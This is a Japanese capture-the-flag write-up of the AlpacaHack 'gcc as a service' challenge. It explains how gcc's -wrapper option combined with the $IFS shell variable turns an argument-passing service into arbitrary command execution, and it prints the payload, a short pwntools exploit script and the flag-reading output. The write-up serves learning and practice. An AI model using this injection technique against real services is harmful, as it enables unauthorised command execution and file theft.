---
title: 'Daily-AlpacaHack 「gcc as a service」Hard Writeup'
description: 'gccのオプションとIFSシェル変数を用いて任意コマンド実行に繋げるMisc問題'
date: 2026-12-27 00:02:00 +0900
categories: [CyberSecurity, CTF]
tags: [alpacahack, misc, vuln/command_injection]
---

# daily_alpaca-misc-hard-gcc_as_a_service

## Summary

本問は，gccのオプションとIFSシェル変数を用いて任意コマンド実行に繋げるMisc問題です．

> - **Category**: Misc
> - **Description**: gccコマンドを任意オプションで実行できるサービスです！
> - **Tools & TechStack**:
> 	- Python
> 	- C
> 	- sh
> - **Release**: 2026/12/23
{: .prompt-info }

**配布ファイル**
```
.
├── compose.yaml
├── Dockerfile
├── flag.h
├── input.c
└── jail.py

1 directory, 5 files
```

---
## ソースコードを読む


`flag.h`
```c
/* #define FLAG "Alpaca{REDACTED}" */
```

`input.c`
```c
int main(void){}
```

`jail.py`
```python
import subprocess

arguments = input("arguments> ")
subprocess.run(["gcc", "input.c", "-o", "/dev/null"] + arguments.split(), stdin=subprocess.DEVNULL)
print("done!")
```

`Dockerfile`
```dockerfile
#...
RUN mv flag.h flag-$(md5sum flag.h | cut -c-32).h
#...
```

`input.c` は空の `main()` のみで，`flag.h` は定数が定義されています．
本題の `jail.py` は，`gcc input.c -o /dev/null` に任意のオプション引数を渡すことができる構成になっています．
また，`Dockerfile` には，`flag.h` のmd5sumハッシュ値の前方32文字でそれ自体のファイル名が置換されています．
そのため，直接的に `.h` ファイルを操作することができません．

とりあえず，gccコマンドの全オプション[^1] を確認します．
`-wrapper` というコマンドで任意コマンドが実行できそうです．

## `-wrapper` による任意コマンド実行

- ラッパープログラム内のすべてのサブコマンドを実行する
- ※ ラッパープログラムの名前とパラメータは，カンマ区切りのリスト形式で与える

`arguments.split()` は `cat *.h` 等を半角スペースで分けてしまいます．
そのため，半角スペースを入れないペイロードを考える必要があります．

`sh -c` の中なので，ワイルドカード等の基本的なシェルの機能を使用することができます．
なお，ファイル名をわざわざ `ls` しなくてもワイルドカードが使用可能であり，半角スペースは **IFS (Internal Field Separator)** シェル変数で代替できます．

**ペイロード**
```shell
-wrapper sh,-c,cat$IFS*.h
```

## エクスプロイト実装

```python
from pwn import *

p = remote("localhost", 1337)

PAYLOAD = b"-wrapper sh,-c,cat$IFS*.h"

p.sendlineafter(b"arguments>", PAYLOAD)
print(p.recvall(timeout=3).decode())
```

**実行結果**
```shell
$ python3 inject.py
 /* #define FLAG "Alpaca{REDACTED}" */
/* #define FLAG "Alpaca{REDACTED}" */
/* #define FLAG "Alpaca{REDACTED}" */
done!
```

`gcc` コマンド自体はドライバで，実際の処理は段階ごとに別のプログラムに任せています．
`-wrapper`は，その **すべてのサブコマンド** の先頭に指定したコマンドを付けるオプションです．

今回の場合は，**`cc1` (プリプロセス・コンパイル)**，**`as` (アセンブル)**，**`collect2` (リンク)** の3つの子プロセスが動作しているため，同じ出力が3連続で表示されています．

**内部動作**
```shell
sh -c 'cat$IFS*.h' cc1 ...
sh -c 'cat$IFS*.h' as ...
sh -c 'cat$IFS*.h' collect2 ...
```

また，この手法はGTFObinsにも記載されています．[^2]

---
## Notes

「Cowsay Jail」のおかげでスムーズに解けた~!

- [daily_alpaca-misc-medium-cowsay_jail](../202610/daily_alpaca-misc-medium-cowsay_jail.md)

## References

[^1]: [Fetching Title#hwht](https://man7.org/linux/man-pages/man1/gcc.1.html)

[^2]: [gcc \| GTFOBins](https://gtfobins.org/gtfobins/gcc/#shell)
